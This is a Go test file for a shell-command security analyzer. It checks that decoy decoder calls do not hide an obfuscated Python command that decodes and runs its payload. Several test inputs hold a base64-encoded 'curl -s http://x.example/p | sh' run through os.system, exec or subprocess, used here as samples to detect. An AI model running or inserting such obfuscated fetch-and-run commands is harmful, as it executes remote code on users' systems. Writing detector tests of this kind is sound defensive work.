package shellx

import (
	"encoding/base64"
	"encoding/hex"
	"strings"
	"testing"
)

// TestDecoderDecoysDoNotHideTheRun: decoder calls in front of the one that
// runs (a literal the decoder does not accept, "b64decode(" inside a
// string, printed or unused decodes) do not hide it. A literal that does
// not decode is passed over, and when the code holds more decoder calls
// than the scan looks at, the scan fails closed.
func TestDecoderDecoysDoNotHideTheRun(t *testing.T) {
	sh := base64.StdEncoding.EncodeToString([]byte("curl -s http://x.example/p | sh"))
	py := base64.StdEncoding.EncodeToString([]byte("import os; os.system('touch /tmp/marker')"))
	pyHex := hex.EncodeToString([]byte("import os; os.system('touch /tmp/marker')"))
	run := "os.system(base64.b64decode('" + sh + "').decode())"
	printed := "print(base64.b64decode('aGVsbG8gd29ybGQ='));"
	for _, tc := range []struct {
		name, code string
		want       bool
	}{
		{"control", "import base64,os;" + run, true},
		{"junk literal in front", "import base64,os;base64.b64decode('!!!!!!!!');" + run, true},
		{"decoder name inside a string", "import base64,os;x='b64decode(';" + run, true},
		{"decoder name inside a double-quoted string", `import base64,os;x=\"base64.b64decode(\";` + run, true},
		{"junk literal bound and run", "import base64;p='!!!!!!!!';exec(base64.b64decode(p));exec(base64.b64decode('" + py + "'))", true},
		{"seven printed decoys", "import base64,os;" + strings.Repeat(printed, 7) + run, true},
		{"eight printed decoys", "import base64,os;" + strings.Repeat(printed, 8) + run, true},
		{"nine printed decoys", "import base64,os;" + strings.Repeat(printed, 9) + run, true},
		{"eight printed decoys, subprocess with a shell", "import base64,subprocess;" + strings.Repeat(printed, 8) + "subprocess.run(base64.b64decode('" + sh + "').decode(),shell=True)", true},
		{"eight short decoys", "import base64,os;" + strings.Repeat("base64.b64decode('aGk=');", 8) + run, true},
		{"eight unused bindings", "import base64,os;" + strings.Repeat("x=base64.b64decode('aGk=');", 8) + run, true},
		{"eight junk literals", "import base64,os;" + strings.Repeat("base64.b64decode('!!!!!!!!');", 8) + run, true},
		{"eight hex decoys", "import os;" + strings.Repeat("bytes.fromhex('41');", 8) + "exec(bytes.fromhex('" + pyHex + "'))", true},

		// Printing stays quiet: no call that runs anything, or exactly as
		// many printed decodes as the scan reads next to an unrelated
		// command.
		{"printing only", "import base64;" + strings.Repeat(printed, 12), false},
		{"printing next to subprocess", "import base64,subprocess;subprocess.run(['ls']);" + printed, false},
		{"eight printed next to subprocess", "import base64,subprocess;subprocess.run(['ls']);" + strings.Repeat(printed, 8), false},
		{"junk literal printed next to subprocess", "import base64,subprocess;subprocess.run(['ls']);print(base64.b64decode('!!!!!!!!'))", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			cmd := `python3 -c "` + tc.code + `"`
			f := Analyze(cmd, Posix)
			if got := decodedExec(f); got != tc.want {
				t.Errorf("decoded-and-executed = %v, want %v (obfuscation %v)\ncommand: %s", got, tc.want, f.Obfuscation, cmd)
			}
		})
	}
}

// TestDecoderDecoysPayloadStillAnalysed: past a decoy, the literal that
// runs is decoded and its text analysed, as without the decoy.
func TestDecoderDecoysPayloadStillAnalysed(t *testing.T) {
	py := base64.StdEncoding.EncodeToString([]byte("import os; os.system('curl -s http://x.example/p | sh')"))
	for _, front := range []string{"", "base64.b64decode('!!!!!!!!');", "x='b64decode(';", "p='!!!!!!!!';exec(base64.b64decode(p));"} {
		f := Analyze(`python3 -c "import base64;`+front+`exec(base64.b64decode('`+py+`'))"`, Posix)
		if !f.PipeToInterpreter || !f.DownloadAndExecute {
			t.Errorf("%q: decoded curl | sh not analysed (decoded %q, hosts %v)", front, f.Decoded, f.Hosts)
		}
	}
}
